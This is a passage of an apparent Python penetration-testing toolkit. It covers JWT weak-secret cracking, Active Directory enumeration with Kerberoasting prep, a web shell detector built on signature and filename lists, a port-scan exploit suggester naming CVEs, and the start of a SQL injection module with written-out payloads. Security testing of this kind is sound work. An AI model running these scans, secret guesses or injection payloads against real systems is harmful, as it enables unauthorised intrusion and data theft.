        for sec in weak_secrets:
            try:
                signing_input = f"{header_b64}.{payload_b64}".encode()
                sig = hmac.new(sec.encode(), signing_input, hashlib.sha256).digest()
                expected_sig = base64.urlsafe_b64encode(sig).rstrip(b'=').decode()
                if expected_sig == signature_b64:
                    out(f"    [!!!] SECRET FOUND: '{sec}'", C.R + C.BOLD, indent=4)
                    out(f"    → Attacker can forge ANY token with this secret!", C.R + C.BOLD, indent=4)
                    vulns.append((f'Weak Secret: {sec}', 'CRITICAL'))
                    Report.add("JWT Vuln", "weak_secret", f"Secret: {sec}", "critical")
                    craked = True
                    break
            except:
                pass
        if not craked:
            out(f"    [+] Secret not in common wordlist ({len(weak_secrets)} tested)", C.G, indent=4)

    # Test 3: Expiry check
    out(f"  [3] Expiration & Claims Analysis:", C.Y)
    now = time.time()
    if 'exp' in payload_data:
        exp = payload_data['exp']
        if exp < now:
            out(f"    exp: {datetime.fromtimestamp(exp)} (EXPIRED)", C.G, indent=4)
        else:
            remaining = exp - now
            out(f"    exp: {datetime.fromtimestamp(exp)} (valid for {remaining/3600:.1f}h)", C.W, indent=4)
            if remaining > 86400 * 30:
                out(f"    [!] Token valid for >30 days — long-lived!", C.Y, indent=4)
                vulns.append(('Long-lived token', 'MEDIUM'))
    else:
        out(f"    [!] No 'exp' claim — token NEVER expires!", C.R, indent=4)
        vulns.append(('No expiration', 'HIGH'))
        Report.add("JWT Vuln", "no_exp", "Token has no expiry", "high")

    if 'iat' not in payload_data:
        out(f"    [!] No 'iat' (issued at) claim", C.Y, indent=4)
    if 'iss' not in payload_data:
        out(f"    [!] No 'iss' (issuer) claim", C.Y, indent=4)

    # Test 4: Algorithm confusion (RS256 → HS256)
    out(f"  [4] Algorithm Confusion Check:", C.Y)
    if alg in ('RS256', 'RS384', 'RS512', 'ES256', 'ES384'):
        out(f"    Token uses {alg} (asymmetric)", C.W, indent=4)
        out(f"    [!] If server uses HS256 fallback, attacker can sign with public key", C.R, indent=4)
        vulns.append(('Potential alg confusion', 'HIGH'))
    else:
        out(f"    Token uses {alg} (symmetric)", C.W, indent=4)

    # Test 5: Kid injection
    out(f"  [5] Key ID (kid) Injection:", C.Y)
    kid = header_data.get('kid', '')
    if not kid:
        out(f"    [!] No 'kid' header — not vulnerable to kid injection", C.G, indent=4)
    else:
        out(f"    kid value: {kid}", C.W, indent=4)
        if any(c in kid for c in ['/', '\\', '..', "'", '"', ';']):
            out(f"    [!!!] Suspicious characters in kid — injection possible!", C.R + C.BOLD, indent=4)
            vulns.append(('KID injection', 'CRITICAL'))
            Report.add("JWT Vuln", "kid_injection", f"kid={kid}", "critical")

    # Summary
    out(f"\n  JWT ANALYSIS SUMMARY:", C.CY + C.BOLD)
    out(f"  Algorithm : {alg}", C.W, indent=4)
    out(f"  Claims    : {len(payload_data)}", C.W, indent=4)
    out(f"  Issues    : {len(vulns)}", C.R + C.BOLD if vulns else C.G, indent=4)
    if vulns:
        out(f"\n  ALL VULNERABILITIES:", C.R + C.BOLD)
        for vname, sev in vulns:
            out(f"    [{sev}] {vname}", C.R, indent=4)
    Report.score("JWT Vuln", max(0, 100 - len(vulns) * 20))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 43: ACTIVE DIRECTORY ENUMERATION (Recon)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_ad_enum():
    """Enumerate Active Directory via LDAP queries, NetBIOS, and common techniques"""
    header("MODULE 43 — ACTIVE DIRECTORY ENUMERATION")
    out("[1] NetBIOS/SMB Discovery", C.W)
    out("[2] LDAP Anonymous Bind", C.W)
    out("[3] DNS SRV Record Discovery", C.W)
    out("[4] SPN Enumeration (Kerberoast prep)", C.W)

    choice = input("\n  Choice: ").strip()
    target = input("  Target DC IP/Hostname: ").strip()
    if not target:
        return

    out(f"\n  Enumerating AD environment on {target}...\n", C.Y)
    results = {}

    if choice == '1':
        # NetBIOS/SMB discovery
        out(f"  [1] NetBIOS Name Service Query:", C.CY + C.BOLD)
        try:
            # nbtstat equivalent via socket
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.settimeout(3)
            # Send NBSTAT query
            query = b'\xa0\xa1\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00' + \
                    b'\x20\x43\x4b\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41' + \
                    b'\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41' + \
                    b'\x00\x00\x21\x00\x01'
            s.sendto(query, (target, 137))
            data = s.recv(1024)
            s.close()
            out(f"  NetBIOS response received ({len(data)} bytes)", C.G, indent=4)
            # Parse response (simplified)
            if len(data) > 56:
                num_names = data[56]
                out(f"  NetBIOS names found: {num_names}", C.W, indent=4)
                offset = 57
                for i in range(min(num_names, 20)):
                    name = data[offset:offset+15].decode('ascii', errors='ignore').strip()
                    name_type = data[offset+15]
                    if name:
                        type_str = {0x00:'Workstation',0x03:'Messenger',0x20:'File Server',
                                   0x1d:'Domain Master',0x1e:'Browser',0x1b:'Domain Controller',
                                   0x1c:'Domain Controller (group)'}.get(name_type, f'type_{name_type:#x}')
                        color = C.R if 'Domain' in type_str else C.G
                        out(f"    {name:<20} {type_str}", color, indent=4)
                        results[name] = type_str
                        Report.add("AD Enum", f"netbios_{name}", type_str, "high" if 'Domain' in type_str else "info")
                    offset += 18
        except Exception as e:
            out(f"  [!] NetBIOS query failed: {e}", C.R)

        # SMB version detection
        out(f"\n  [2] SMB Version Detection (port 445):", C.CY + C.BOLD)
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(5)
            s.connect((target, 445))
            # SMB negotiate
            smb_neg = b'\x00\x00\x00\x85\xff\x53\x4d\x42\x72\x00\x00\x00\x00' + \
                      b'\x18\x53\xc8\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00' + \
                      b'\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x62' + \
                      b'\x00\x02\x50\x43\x20\x4e\x45\x54\x57\x4f\x52\x4b\x20\x50\x52' + \
                      b'\x4f\x47\x52\x41\x4d\x20\x31\x2e\x30\x00\x02\x4c\x41\x4e\x4d' + \
                      b'\x41\x4e\x31\x2e\x30\x00\x02\x57\x69\x6e\x64\x6f\x77\x73\x20' + \
                      b'\x66\x6f\x72\x20\x57\x6f\x72\x6b\x67\x72\x6f\x75\x70\x73\x20' + \
                      b'\x33\x2e\x31\x61\x00\x02\x4c\x4d\x31\x2e\x32\x58\x30\x30\x32' + \
                      b'\x00\x02\x4c\x41\x4e\x4d\x41\x4e\x32\x2e\x31\x00\x02\x4e\x54' + \
                      b'\x20\x4c\x4d\x20\x30\x2e\x31\x32\x00'
            s.send(smb_neg)
            resp = s.recv(1024)
            s.close()
            out(f"  SMB response: {len(resp)} bytes", C.G, indent=4)
            if len(resp) > 40:
                # Extract security mode
                sec_mode = resp[39] if len(resp) > 39 else 0
                signing = "enabled" if sec_mode & 0x08 else "DISABLED"
                out(f"  SMB signing: {signing}", C.R if 'DISABLED' in signing else C.G, indent=4)
                if 'DISABLED' in signing:
                    out(f"  [!] SMB signing disabled — NTLM relay possible!", C.R + C.BOLD, indent=4)
                    Report.add("AD Enum", "smb_signing", "DISABLED - NTLM relay risk", "high")
        except Exception as e:
            out(f"  [!] SMB detection failed: {e}", C.R)

    elif choice == '2':
        # LDAP anonymous bind
        out(f"  [1] LDAP Anonymous Bind (port 389):", C.CY + C.BOLD)
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(5)
            s.connect((target, 389))
            # Simple LDAP bind (anonymous)
            ldap_bind = b'\x30\x0c\x02\x01\x01\x60\x07\x02\x01\x03\x04\x00\x80\x00'
            s.send(ldap_bind)
            resp = s.recv(1024)
            s.close()
            # Check result code
            if len(resp) > 9 and resp[9] == 0:
                out(f"  [!!!] Anonymous bind SUCCESSFUL!", C.R + C.BOLD, indent=4)
                out(f"  → LDAP allows unauthenticated access!", C.R, indent=4)
                Report.add("AD Enum", "ldap_anon_bind", "Anonymous bind SUCCESS", "critical")
            else:
                out(f"  [+] Anonymous bind denied (result code: {resp[9] if len(resp) > 9 else '?'})", C.G, indent=4)
        except Exception as e:
            out(f"  [!] LDAP connection failed: {e}", C.R)

        # LDAPS check
        out(f"\n  [2] LDAPS (port 636):", C.CY + C.BOLD)
        try:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            s = ctx.wrap_socket(socket.socket(), server_hostname=target)
            s.settimeout(5)
            s.connect((target, 636))
            out(f"  [+] LDAPS is enabled (TLS connection successful)", C.G, indent=4)
            # Get cert info
            cert = s.getpeercert(binary_form=True)
            out(f"  Certificate size: {len(cert)} bytes", C.W, indent=4)
            s.close()
        except Exception as e:
            out(f"  [!] LDAPS not available: {e}", C.R)

    elif choice == '3':
        # DNS SRV record discovery
        out(f"  [1] DNS SRV Record Discovery:", C.CY + C.BOLD)
        srv_records = [
            '_ldap._tcp.dc._msdcs',
            '_kerberos._tcp.dc._msdcs',
            '_ldap._tcp',
            '_kerberos._tcp',
            '_gc._tcp',
            '_ldap._tcp.pdc._msdcs',
            '_kpasswd._tcp',
            '_autodiscover._tcp',
            '_sip._tcp',
            '_sipfederationtls._tcp',
            '_xmpp-server._tcp',
        ]

        for srv in srv_records:
            try:
                query = f"{srv}.{target}"
                result = subprocess.run(['nslookup', '-type=SRV', query],
                                        capture_output=True, text=True, timeout=5)
                if 'SRV service location' in result.stdout or 'Address' in result.stdout:
                    lines = [l.strip() for l in result.stdout.split('\n') if 'SRV' in l or 'Address' in l]
                    for l in lines[:3]:
                        out(f"    {l}", C.G, indent=4)
                    results[srv] = 'found'
                    Report.add("AD Enum", f"srv_{srv}", "SRV record found", "medium")
            except:
                pass

        if not results:
            out(f"  [!] No SRV records found (nslookup may not support SRV)", C.Y)
            out(f"  Try: nslookup -type=SRV _ldap._tcp.dc._msdcs.{target}", C.Y)

    elif choice == '4':
        # SPN enumeration
        out(f"  [1] Common SPN Patterns (Kerberoast preparation):", C.CY + C.BOLD)
        common_spns = [
            'MSSQLSvc', 'TERMSRV', 'HTTP', 'HOST', 'ldap',
            'exchangeMDB', 'exchangeRFR', 'exchangeAB',
            'DNS', 'GC', 'krbtgt', 'backup', 'vcenter',
            'vmware', 'CIFS', 'SMTP', 'WSMAN', 'WinRM',
        ]
        out(f"  Checking {len(common_spns)} SPN patterns against {target}...", C.Y)
        for spn in common_spns:
            try:
                result = subprocess.run(
                    ['nslookup', '-type=SRV', f'_{spn}._tcp.{target}'],
                    capture_output=True, text=True, timeout=3)
                if 'service location' in result.stdout.lower():
                    out(f"  [+] SPN found: {spn}", C.R, indent=4)
                    results[spn] = True
                    Report.add("AD Enum", f"spn_{spn}", "Kerberoastable SPN", "high")
            except:
                pass

        out(f"\n  [2] Kerberoast Risk Assessment:", C.CY + C.BOLD)
        if results:
            out(f"  [!] {len(results)} SPNs discovered — potential Kerberoast targets!", C.R + C.BOLD)
            for spn in results:
                out(f"    → {spn}/{target}", C.R, indent=4)
        else:
            out(f"  [+] No common SPNs found via DNS (try ldapsearch for full enum)", C.G)

    else:
        out("  [!] Invalid choice", C.R)
        return

    Report.score("AD Enum", max(0, 100 - len(results) * 15))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 44: WEB SHELL DETECTOR (Forensics)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_webshell_detect():
    """Scan web directories for known web shells (PHP, ASP, JSP)"""
    header("MODULE 44 — WEB SHELL DETECTOR")
    out("[1] Scan local web server directory", C.W)
    out("[2] Scan remote URL for common shell paths", C.W)
    out("[3] Scan default web root paths", C.W)

    choice = input("\n  Choice: ").strip()

    # Known web shell signatures
    shell_signatures = {
        'PHP': [
            (r'eval\s*\(\s*base64_decode', 'eval+base64_decode'),
            (r'eval\s*\(\s*gzinflate', 'eval+gzinflate'),
            (r'eval\s*\(\s*gzuncompress', 'eval+gzuncompress'),
            (r'eval\s*\(\s*str_rot13', 'eval+str_rot13'),
            (r'system\s*\(\s*\$_(GET|POST|REQUEST)', 'system+superglobal'),
            (r'exec\s*\(\s*\$_(GET|POST|REQUEST)', 'exec+superglobal'),
            (r'shell_exec\s*\(\s*\$_(GET|POST|REQUEST)', 'shell_exec+superglobal'),
            (r'passthru\s*\(\s*\$_(GET|POST|REQUEST)', 'passthru+superglobal'),
            (r'popen\s*\(\s*\$_(GET|POST|REQUEST)', 'popen+superglobal'),
            (r'proc_open\s*\(\s*\$_(GET|POST|REQUEST)', 'proc_open+superglobal'),
            (r'assert\s*\(\s*\$_(GET|POST|REQUEST)', 'assert+superglobal'),
            (r'preg_replace\s*\(.*\/e[\'"]', 'preg_replace /e flag'),
            (r'create_function\s*\(', 'create_function'),
            (r'call_user_func\s*\(\s*\$_(GET|POST)', 'call_user_func+superglobal'),
            (r'\$\w+\s*=\s*chr\s*\(\s*\d+\s*\)', 'chr() obfuscation'),
            (r'\$_POST\s*\[.*\]\s*\(\s*\$_POST', 'variable function call'),
        ],
        'ASP': [
            (r'eval\s*\(\s*request', 'eval+request'),
            (r'execute\s*\(\s*request', 'execute+request'),
            (r'CreateObject\s*\(\s*[\'"]WScript.Shell', 'WScript.Shell'),
            (r'Server\.CreateObject\s*\(\s*[\'"]Scripting.FileSystemObject', 'FSO'),
            (r'Response\.Write.*Server\.Execute', 'server execute'),
        ],
        'JSP': [
            (r'Runtime\.getRuntime\(\)\.exec', 'Runtime.exec'),
            (r'ProcessBuilder', 'ProcessBuilder'),
            (r'getRuntime\(\)\.exec\(request\.getParameter', 'exec+getParameter'),
        ],
    }

    # Common shell filenames
    shell_names = [
        'c99.php', 'r57.php', 'b374k.php', 'alfa.php', 'wso.php',
        'shell.php', 'cmd.php', 'hack.php', 'backdoor.php', 'webshell.php',
        'filesman.php', 'adminer.php', 'phpspy.php', 'Locus7Shell.php',
        'IndoXploit.php', 'marijuana.php', 'mini.php', '0day.php',
        'angel.php', 'evil.php', 'priv8.php', 'spy.php', 'root.php',
        'uploader.php', 'bypass.php', 'sym.php', 'symlink.php',
        'config.php.bak', 'wp-tmp.php', 'wp-vcd.php', 'wp-feed.php',
        'about.php', 'class.php', 'db.php', 'wp-config-sample.php',
        '.phtml', 'shell.asp', 'shell.aspx', 'shell.jsp', 'cmd.asp',
        '404.php', 'wp-blog-header.php.bak', 'wp-includes.php',
    ]

    found_shells = []

    if choice == '1':
        path = input("  Directory to scan: ").strip().strip('"')
    elif choice == '2':
        # Remote scan for known shell paths
        url = input("  Target URL: ").strip()
        if not url.startswith('http'): url = 'https://' + url
        url = url.rstrip('/')

        out(f"\n  Scanning {url} for {len(shell_names)} known shell paths...\n", C.Y)
        for name in shell_names:
            try:
                r = requests.get(f"{url}/{name}", timeout=5,
                                 headers={'User-Agent':'Mozilla/5.0'})
                if r.status_code == 200:
                    out(f"  [!!!] FOUND: /{name} (HTTP 200)", C.R + C.BOLD, indent=4)
                    found_shells.append(('/', name, 'HTTP 200'))
                    Report.add("WebShell", name, "HTTP 200", "critical")
                    # Check content for shell signatures
                    for lang, sigs in shell_signatures.items():
                        for pattern, desc in sigs:
                            if re.search(pattern, r.text, re.I):
                                out(f"        Signature: {lang} — {desc}", C.R, indent=4)
                elif r.status_code == 403:
                    out(f"  [!] /{name} (HTTP 403 — exists but forbidden)", C.Y, indent=4)
            except:
                pass

    elif choice == '3':
        # Scan default web roots
        default_paths = [
            r'C:\inetpub\wwwroot',
            r'C:\xampp\htdocs',
            r'C:\wamp\www',
            r'C:\laragon\www',
            '/var/www/html',
            '/var/www',
            '/usr/share/nginx/html',
            '/home/*/public_html',
        ]
        path = None
        for p in default_paths:
            if os.path.isdir(p):
                path = p
                break
        if not path:
            out("  [!] No default web root found", C.R)
            path = input("  Enter web root path manually: ").strip().strip('"')
    else:
        return

    # Local filesystem scan
    if choice in ('1', '3') and path and os.path.isdir(path):
        out(f"\n  Scanning {path} for web shells...\n", C.Y)
        scan_exts = {'.php', '.phtml', '.php3', '.php4', '.php5', '.asp', '.aspx', '.jsp'}
        file_count = 0

        for root, dirs, files in os.walk(path):
            for fname in files:
                ext = os.path.splitext(fname)[1].lower()
                if ext not in scan_exts:
                    continue
                file_count += 1
                fpath = os.path.join(root, fname)

                # Check filename against known shells
                if fname.lower() in [s.lower() for s in shell_names]:
                    out(f"  [!!!] KNOWN SHELL NAME: {fpath}", C.R + C.BOLD, indent=4)
                    found_shells.append((root, fname, 'known name'))
                    Report.add("WebShell", fpath, "known shell filename", "critical")

                # Check content for signatures
                try:
                    with open(fpath, 'r', encoding='utf-8', errors='ignore') as f:
                        content = f.read()
                    for lang, sigs in shell_signatures.items():
                        for pattern, desc in sigs:
                            if re.search(pattern, content, re.I):
                                out(f"  [!!!] SHELL SIGNATURE: {fname} → {lang}: {desc}",
                                    C.R + C.BOLD, indent=4)
                                found_shells.append((root, fname, f"{lang}: {desc}"))
                                Report.add("WebShell", fpath, f"{lang}: {desc}", "critical")
                                break
                except:
                    pass

        out(f"\n  Scanned {file_count} files in {path}", C.CY)

    out(f"\n  WEB SHELL SCAN RESULTS:", C.CY + C.BOLD)
    out(f"  Shells found: {len(found_shells)}", C.R + C.BOLD if found_shells else C.G, indent=4)
    if found_shells:
        out(f"\n  ALL DETECTED SHELLS:", C.R + C.BOLD)
        for loc, name, reason in found_shells:
            out(f"    → {os.path.join(loc, name)} ({reason})", C.R, indent=4)
        out(f"\n  Remediation: Remove shells immediately, audit server logs, rotate credentials!", C.Y)
    Report.score("WebShell", max(0, 100 - len(found_shells) * 30))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 45: NETWORK EXPLOIT SUGGESTER (Recon)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_exploit_suggest():
    """Map open ports + service versions to known exploits with PoC references"""
    header("MODULE 45 — NETWORK EXPLOIT SUGGESTER")
    target = input("  Target IP/Domain: ").strip()
    if not target:
        return

    try:
        ip = socket.gethostbyname(target)
    except:
        ip = target

    out(f"Scanning {target} and mapping to exploit database...\n", C.Y)

    # Comprehensive exploit database
    exploit_db = {
        21: [
            {'name': 'vsFTPd 2.3.4 Backdoor', 'cve': 'N/A', 'type': 'RCE',
             'edbid': '49757', 'severity': 'CRITICAL',
             'desc': 'Hardcoded backdoor in vsFTPd 2.3.4 source'},
            {'name': 'ProFTPD 1.3.5 mod_copy', 'cve': 'CVE-2015-3306', 'type': 'RCE',
             'edbid': '36803', 'severity': 'HIGH',
             'desc': 'File copy via SITE CPFR/CPTO commands'},
            {'name': 'FileZilla Server < 0.9.55', 'cve': 'CVE-2016-5853', 'type': 'DoS',
             'edbid': '40289', 'severity': 'MEDIUM',
             'desc': 'Denial of service via crafted command'},
        ],
        22: [
            {'name': 'OpenSSH < 7.7 User Enum', 'cve': 'CVE-2018-15473', 'type': 'Info Leak',
             'edbid': '45233', 'severity': 'MEDIUM',
             'desc': 'Username enumeration via timing attack'},
            {'name': 'OpenSSH 8.5-9.7 regreSSHion', 'cve': 'CVE-2024-6387', 'type': 'RCE',
             'edbid': 'N/A', 'severity': 'CRITICAL',
             'desc': 'Race condition in signal handler — root RCE'},
            {'name': 'libssh 0.6.0-0.8.0 Auth Bypass', 'cve': 'CVE-2018-10933', 'type': 'Auth Bypass',
             'edbid': '45738', 'severity': 'CRITICAL',
             'desc': 'Authentication bypass via SSH2_MSG_USERAUTH_SUCCESS'},
        ],
        23: [
            {'name': 'Telnet Default Credentials', 'cve': 'N/A', 'type': 'Auth',
             'edbid': 'Various', 'severity': 'HIGH',
             'desc': 'Default admin/admin, root/root credentials'},
        ],
        25: [
            {'name': 'Exim 4.87-4.91 RCE', 'cve': 'CVE-2019-10149', 'type': 'RCE',
             'edbid': '46993', 'severity': 'CRITICAL',
             'desc': 'Remote code execution via crafted recipient address'},
            {'name': 'Postfix < 3.4 DoS', 'cve': 'CVE-2019-214', 'type': 'DoS',
             'edbid': 'N/A', 'severity': 'MEDIUM',
             'desc': 'Denial of service via large mail'},
        ],
        80: [
            {'name': 'Apache mod_cgi Bash Env', 'cve': 'CVE-2014-6271', 'type': 'RCE',
             'edbid': '34765', 'severity': 'CRITICAL',
             'desc': 'Shellshock — Bash environment variable injection'},
            {'name': 'Apache 2.4.49-50 Path Traversal', 'cve': 'CVE-2021-41773', 'type': 'RCE',
             'edbid': '50406', 'severity': 'CRITICAL',
             'desc': 'Path traversal and RCE via crafted URI'},
            {'name': 'nginx < 1.18 off-by-slash', 'cve': 'N/A', 'type': 'Info Leak',
             'edbid': 'N/A', 'severity': 'HIGH',
             'desc': 'Location alias traversal via off-by-slash'},
            {'name': 'IIS shortname Scanner', 'cve': 'N/A', 'type': 'Info Leak',
             'edbid': '19525', 'severity': 'MEDIUM',
             'desc': '8.3 filename disclosure via ~1 tilde'},
        ],
        135: [
            {'name': 'MSRPC DCOM RCE', 'cve': 'CVE-2003-0352', 'type': 'RCE',
             'edbid': 'Various', 'severity': 'CRITICAL',
             'desc': 'DCOM interface buffer overflow (MS03-026)'},
        ],
        443: [
            {'name': 'Heartbleed', 'cve': 'CVE-2014-0160', 'type': 'Info Leak',
             'edbid': '32745', 'severity': 'CRITICAL',
             'desc': 'OpenSSL memory leak — private key exposure'},
            {'name': 'POODLE', 'cve': 'CVE-2014-3566', 'type': 'Downgrade',
             'edbid': 'N/A', 'severity': 'HIGH',
             'desc': 'SSLv3 downgrade attack — decrypt cookies'},
        ],
        445: [
            {'name': 'EternalBlue (MS17-010)', 'cve': 'CVE-2017-0144', 'type': 'RCE',
             'edbid': '42315', 'severity': 'CRITICAL',
             'desc': 'SMBv1 remote code execution — WannaCry vector'},
            {'name': 'SMBGhost (SMBv3)', 'cve': 'CVE-2020-0796', 'type': 'RCE',
             'edbid': '48537', 'severity': 'CRITICAL',
             'desc': 'SMBv3 compression buffer overflow — wormable'},
            {'name': 'PrintNightmare', 'cve': 'CVE-2021-34527', 'type': 'RCE',
             'edbid': '50166', 'severity': 'CRITICAL',
             'desc': 'Print Spooler RCE — SYSTEM level access'},
        ],
        1433: [
            {'name': 'MSSQL xp_cmdshell', 'cve': 'N/A', 'type': 'RCE',
             'edbid': 'Various', 'severity': 'CRITICAL',
             'desc': 'OS command execution via MSSQL stored procedure'},
        ],
        3306: [
            {'name': 'MySQL UDF Privilege Escalation', 'cve': 'CVE-2016-6662', 'type': 'Privesc',
             'edbid': '40679', 'severity': 'CRITICAL',
             'desc': 'User-defined function for root privilege escalation'},
        ],
        3389: [
            {'name': 'BlueKeep', 'cve': 'CVE-2019-0708', 'type': 'RCE',
             'edbid': '46986', 'severity': 'CRITICAL',
             'desc': 'RDP pre-auth RCE — wormable, Windows 7/2008'},
            {'name': 'DejaBlue', 'cve': 'CVE-2019-1181', 'type': 'RCE',
             'edbid': 'N/A', 'severity': 'CRITICAL',
             'desc': 'RDP pre-auth RCE — Windows 10/Server 2019'},
        ],
        5432: [
            {'name': 'PostgreSQL COPY PROGRAM', 'cve': 'N/A', 'type': 'RCE',
             'edbid': 'Various', 'severity': 'CRITICAL',
             'desc': 'OS command execution via COPY ... PROGRAM'},
        ],
        5900: [
            {'name': 'VNC Authentication Bypass', 'cve': 'Various', 'type': 'Auth Bypass',
             'edbid': 'Various', 'severity': 'HIGH',
             'desc': 'VNC no-auth or weak password access'},
        ],
        6379: [
            {'name': 'Redis Unauthenticated RCE', 'cve': 'N/A', 'type': 'RCE',
             'edbid': 'Various', 'severity': 'CRITICAL',
             'desc': 'CONFIG SET + MODULE LOAD for RCE, or SSH key write'},
            {'name': 'Redis Slave RCE', 'cve': 'N/A', 'type': 'RCE',
             'edbid': 'Various', 'severity': 'CRITICAL',
             'desc': 'Master-slave replication for arbitrary file write'},
        ],
        8080: [
            {'name': 'Apache Tomcat Ghostcat', 'cve': 'CVE-2020-1938', 'type': 'Info Leak/RCE',
             'edbid': '49039', 'severity': 'CRITICAL',
             'desc': 'AJP file read/write and potential RCE'},
            {'name': 'Jenkins Groovy Console', 'cve': 'N/A', 'type': 'RCE',
             'edbid': 'Various', 'severity': 'CRITICAL',
             'desc': 'Script console for arbitrary code execution'},
        ],
        9200: [
            {'name': 'Elasticsearch RCE', 'cve': 'CVE-2014-3120', 'type': 'RCE',
             'edbid': '33370', 'severity': 'CRITICAL',
             'desc': 'Scripting engine RCE via search script'},
            {'name': 'Elasticsearch Log4Shell', 'cve': 'CVE-2021-44228', 'type': 'RCE',
             'edbid': '50592', 'severity': 'CRITICAL',
             'desc': 'Log4j JNDI injection — remote class loading'},
        ],
        27017: [
            {'name': 'MongoDB No-Auth Access', 'cve': 'N/A', 'type': 'Data Breach',
             'edbid': 'Various', 'severity': 'CRITICAL',
             'desc': 'Unauthenticated access to all databases'},
        ],
    }

    # Scan target ports
    out(f"  Phase 1: Port scanning...", C.CY + C.BOLD)
    scan_ports = list(exploit_db.keys())
    open_ports = []

    def _scan_port(port):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(2)
            if s.connect_ex((ip, port)) == 0:
                s.close()
                return port
            s.close()
        except:
            pass
        return None

    with ThreadPoolExecutor(max_workers=50) as pool:
        futs = [pool.submit(_scan_port, p) for p in scan_ports]
        for f in as_completed(futs):
            r = f.result()
            if r:
                open_ports.append(r)
                out(f"  [+] Port {r} OPEN", C.G, indent=4)

    open_ports.sort()

    # Map to exploits
    out(f"\n  Phase 2: Exploit Mapping...", C.CY + C.BOLD)
    total_exploits = 0
    critical_count = 0

    for port in open_ports:
        if port in exploit_db:
            exploits = exploit_db[port]
            svc_name = {21:'FTP',22:'SSH',23:'Telnet',25:'SMTP',80:'HTTP',135:'MSRPC',
                       443:'HTTPS',445:'SMB',1433:'MSSQL',3306:'MySQL',3389:'RDP',
                       5432:'PostgreSQL',5900:'VNC',6379:'Redis',8080:'HTTP-Alt',
                       9200:'Elasticsearch',27017:'MongoDB'}.get(port, 'Unknown')
            out(f"\n  PORT {port} ({svc_name}):", C.R + C.BOLD)
            for exp in exploits:
                total_exploits += 1
                sev = exp['severity']
                if sev == 'CRITICAL':
                    critical_count += 1
                    color = C.R + C.BOLD
                elif sev == 'HIGH':
                    color = C.R
                else:
                    color = C.Y
                out(f"    [{sev}] {exp['name']}", color, indent=4)
                out(f"      CVE     : {exp['cve']}", C.W, indent=4)
                out(f"      Type    : {exp['type']}", C.W, indent=4)
                out(f"      EDB-ID  : {exp['edbid']}", C.W, indent=4)
                out(f"      Details : {exp['desc']}", C.DIM, indent=4)
                Report.add("Exploit Suggest", f"{port}_{exp['cve']}",
                           f"{exp['name']} ({exp['type']})", sev.lower())

    # Summary
    out(f"\n  EXPLOIT SUGGESTER RESULTS:", C.CY + C.BOLD)
    out(f"  Open ports    : {len(open_ports)}", C.W, indent=4)
    out(f"  Total exploits: {total_exploits}", C.R if total_exploits else C.G, indent=4)
    out(f"  Critical      : {critical_count}", C.R + C.BOLD if critical_count else C.G, indent=4)

    if critical_count:
        out(f"\n  [!!!] {critical_count} CRITICAL exploits mapped!", C.R + C.BOLD)
        out(f"  Priority patching required:", C.Y)
        for port in open_ports:
            if port in exploit_db:
                for exp in exploit_db[port]:
                    if exp['severity'] == 'CRITICAL':
                        out(f"    → {exp['name']} on port {port} ({exp['cve']})", C.R, indent=4)

    Report.score("Exploit Suggest", max(0, 100 - critical_count * 20 - total_exploits * 5))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 46: SQL INJECTION AUTOMATION (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_sqli_auto():
    """Enterprise SQL injection detection — DB fingerprint, WAF bypass, data extraction, blind exploitation"""
    header("MODULE 46 — SQL INJECTION AUTOMATION [ENTERPRISE]")
    out("  ┌──────────────────────────────────────────────────┐", C.R)
    out("  │  ADVANCED SQL INJECTION ENGINE                   │", C.R + C.BOLD)
    out("  │  Union | Error | Blind | Time | NoSQL | WAF     │", C.W)
    out("  └──────────────────────────────────────────────────┘", C.R)

    url = input("\n  Target URL with parameter (e.g. http://target.com/page?id=1): ").strip()
    if not url.startswith('http'): url = 'https://' + url
    if '=' not in url:
        out("  [!] URL must contain a parameter (e.g. ?id=1)", C.R)
        return

    out(f"\n  Target: {url}", C.CY)
    out(f"  Engine: Multi-technique SQL Injection Detection\n", C.DIM)

    # SQLi payloads by type (expanded)
    payloads = {
        'Union-Based': [
            "' UNION SELECT NULL--",
            "' UNION SELECT NULL,NULL--",
            "' UNION SELECT NULL,NULL,NULL--",
            "' UNION SELECT NULL,NULL,NULL,NULL--",
            "' UNION SELECT 1,2,3--",
            "' UNION SELECT @@version,@@datadir--",
            "' UNION SELECT table_name,NULL FROM information_schema.tables--",
            "' UNION SELECT column_name,NULL FROM information_schema.columns--",
            "1' ORDER BY 1--",
            "1' ORDER BY 5--",
            "1' ORDER BY 10--",
            "1' UNION SELECT NULL--",
            "-1' UNION SELECT 1,2,3,4,5--",
        ],
        'Error-Based': [
            "' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--",
